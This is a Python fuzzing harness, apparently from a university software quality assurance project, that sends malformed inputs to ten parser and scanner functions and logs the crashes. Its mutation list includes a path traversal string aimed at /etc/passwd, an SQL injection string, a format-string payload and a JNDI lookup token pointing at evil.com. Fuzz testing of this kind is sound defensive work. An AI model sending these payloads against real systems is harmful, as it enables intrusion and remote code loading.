#!/usr/bin/env python3
"""
Automated Fuzzing Engine for COMP6710 SQA Project
Targets the following 10 methods in parser.py and scanner.py:

parser.keyMiner(dic_, value)
parser.getKeyRecursively(dict_, list2hold, depth_=0)
parser.getValuesRecursively(dict_)
parser.getValsFromKey(dict_, target, list_holder)
parser.getSingleDict4MultiDocs(lis_dic)
scanner.isValidUserName(uName)
scanner.isValidPasswordName(pName)
scanner.isValidKey(keyName)
scanner.getItemFromSecret(dict_sec, pos)
scanner.checkIfValidSecret(single_config_val)

"""

import sys
import os
import traceback
from datetime import datetime

from parser import (
    keyMiner,
    getKeyRecursively,
    getValuesRecursively,
    getValsFromKey,
    getSingleDict4MultiDocs,
)
from scanner import (
    isValidUserName,
    isValidPasswordName,
    isValidKey,
    getItemFromSecret,
    checkIfValidSecret,
)

# ---------------------------------------------------------
# Fuzz Mutation Payloads
# ---------------------------------------------------------
PRIMITIVE_MUTATIONS = [
    "",                         # Empty string
    "A" * 2048,                 # Buffer overflow simulation
    "\x00",                     # Null byte
    "\x00\x00\x00\x00",         # Multi-null
    "../../../etc/passwd",      # Path traversal
    "'; DROP TABLE tbl; --",    # SQL-like injection string
    "%s%s%s%s%n",               # Format string exploit attempt
    "${jndi:ldap://evil.com}",  # Injection token
    "admin\nroot",              # Multiline string injection
    "\r\n\r\n",                 # CRLF
    "🚀🔥✨",                   # Multi-byte UTF-8 emoji
    None,                       # NoneType violation
    0,                          # Zero
    -1,                         # Negative integer
    sys.maxsize,                # Max integer boundary
    -sys.maxsize - 1,           # Min integer boundary
    float("inf"),               # Infinity
    float("nan"),               # Not-a-Number
    True,                       # Boolean
    [],                         # Empty list
    {},                         # Empty dictionary
]

STRUCTURAL_MUTATIONS = [
    None,
    [],
    [None],
    ["test", 123, None],
    {},
    {"key": None},
    {123: "numeric_key"},
    {None: "none_key"},
    {"nested": {"inner": {"deep": None}}},
]


# ---------------------------------------------------------
# Test Harness Execution Layer
# ---------------------------------------------------------
class Fuzzer:
    def __init__(self):
        self.crashes = []
        self.total_executions = 0

    def record_crash(self, method_name, payload_desc, exception_obj):
        tb_lines = traceback.format_exc().strip().split("\n")
        last_tb_line = tb_lines[-1] if tb_lines else str(exception_obj)

        crash_info = {
            "method": method_name,
            "payload": payload_desc,
            "exception_type": type(exception_obj).__name__,
            "message": str(exception_obj),
            "traceback": traceback.format_exc(),
            "summary": last_tb_line,
        }

        self.crashes.append(crash_info)
        print(f"  [CRASH] {method_name} failed with {type(exception_obj).__name__}: {exception_obj}")

    def execute_test(self, method_name, func, *args):
        self.total_executions += 1
        arg_repr = ", ".join(repr(a)[:50] + ("..." if len(repr(a)) > 50 else "") for a in args)

        try:
            func(*args)
        except Exception as e:
            self.record_crash(method_name, arg_repr, e)

    def run_all(self):
        print(f"[{datetime.now().isoformat()}] Starting fuzzing pipeline across 10 methods...")

        # ---------------------------------------------------------
        # 1. parser.keyMiner(dic_, value)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 1: parser.keyMiner ---")
        for struct in STRUCTURAL_MUTATIONS:
            for p in PRIMITIVE_MUTATIONS:
                self.execute_test("parser.keyMiner", keyMiner, struct, p)

        # ---------------------------------------------------------
        # 2. parser.getKeyRecursively(dict_, list2hold, depth_=0)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 2: parser.getKeyRecursively ---")
        for struct in STRUCTURAL_MUTATIONS:
            self.execute_test("parser.getKeyRecursively", getKeyRecursively, struct, [])
            self.execute_test("parser.getKeyRecursively", getKeyRecursively, struct, None)

        # ---------------------------------------------------------
        # 3. parser.getValuesRecursively(dict_)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 3: parser.getValuesRecursively ---")
        for struct in STRUCTURAL_MUTATIONS:
            self.execute_test("parser.getValuesRecursively", getValuesRecursively, struct)

        # ---------------------------------------------------------
        # 4. parser.getValsFromKey(dict_, target, list_holder)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 4: parser.getValsFromKey ---")
        for struct in STRUCTURAL_MUTATIONS:
            for target in ["spec", "metadata", None, 123, "\x00"]:
                self.execute_test("parser.getValsFromKey", getValsFromKey, struct, target, [])
                self.execute_test("parser.getValsFromKey", getValsFromKey, struct, target, None)

        # ---------------------------------------------------------
        # 5. parser.getSingleDict4MultiDocs(lis_dic)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 5: parser.getSingleDict4MultiDocs ---")
        for struct in STRUCTURAL_MUTATIONS:
            self.execute_test("parser.getSingleDict4MultiDocs", getSingleDict4MultiDocs, struct)

        # ---------------------------------------------------------
        # 6. scanner.isValidUserName(uName)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 6: scanner.isValidUserName ---")
        for p in PRIMITIVE_MUTATIONS:
            self.execute_test("scanner.isValidUserName", isValidUserName, p)

        # ---------------------------------------------------------
        # 7. scanner.isValidPasswordName(pName)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 7: scanner.isValidPasswordName ---")
        for p in PRIMITIVE_MUTATIONS:
            self.execute_test("scanner.isValidPasswordName", isValidPasswordName, p)

        # ---------------------------------------------------------
        # 8. scanner.isValidKey(keyName)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 8: scanner.isValidKey ---")
        for p in PRIMITIVE_MUTATIONS:
            self.execute_test("scanner.isValidKey", isValidKey, p)

        # ---------------------------------------------------------
        # 9. scanner.getItemFromSecret(dict_sec, pos)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 9: scanner.getItemFromSecret ---")
        for struct in STRUCTURAL_MUTATIONS:
            for pos in [0, 1, -1, 99999, None, "bad_index"]:
                self.execute_test("scanner.getItemFromSecret", getItemFromSecret, struct, pos)

        # ---------------------------------------------------------
        # 10. scanner.checkIfValidSecret(single_config_val)
        # ---------------------------------------------------------
        print("--- Fuzzing Target 10: scanner.checkIfValidSecret ---")
        for p in PRIMITIVE_MUTATIONS:
            self.execute_test("scanner.checkIfValidSecret", checkIfValidSecret, p)
        for s in STRUCTURAL_MUTATIONS:
            self.execute_test("scanner.checkIfValidSecret", checkIfValidSecret, s)

        self.generate_report()

    def generate_report(self):
        print("\n" + "=" * 60)
        print("FUZZING ENGINE SUMMARY")
        print("=" * 60)
        print(f"Total Invocations Tested: {self.total_executions}")
        print(f"Total Discovered Crashes: {len(self.crashes)}")

        # Group crashes by method
        crashes_by_method = {}
        for c in self.crashes:
            crashes_by_method.setdefault(c["method"], []).append(c)

        for method, m_crashes in crashes_by_method.items():
            print(f"- {method}: {len(m_crashes)} crashes")

        # Write detailed post-mortem report to disk
        with open("fuzz_report.txt", "w") as f:
            f.write("=" * 70 + "\n")
            f.write("COMP 5710/6710 - AUTOMATED DEFECT & FUZZING REPORT\n")
            f.write(f"Generated at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total Executions: {self.total_executions}\n")
            f.write(f"Total Defects/Unhandled Exceptions: {len(self.crashes)}\n")
            f.write("=" * 70 + "\n\n")

            for idx, c in enumerate(self.crashes, start=1):
                f.write(f"Defect #{idx}\n")
                f.write(f"Target Method  : {c['method']}\n")
                f.write(f"Payload Used   : {c['payload']}\n")
                f.write(f"Exception Class: {c['exception_type']}\n")
                f.write(f"Error Message  : {c['message']}\n")
                f.write("Traceback:\n")
                f.write(c["traceback"])
                f.write("\n" + "-" * 70 + "\n")

        print("\n[+] Full defect report saved to: fuzz_report.txt")


if __name__ == "__main__":
    fuzzer = Fuzzer()
    fuzzer.run_all()
    sys.exit(0)
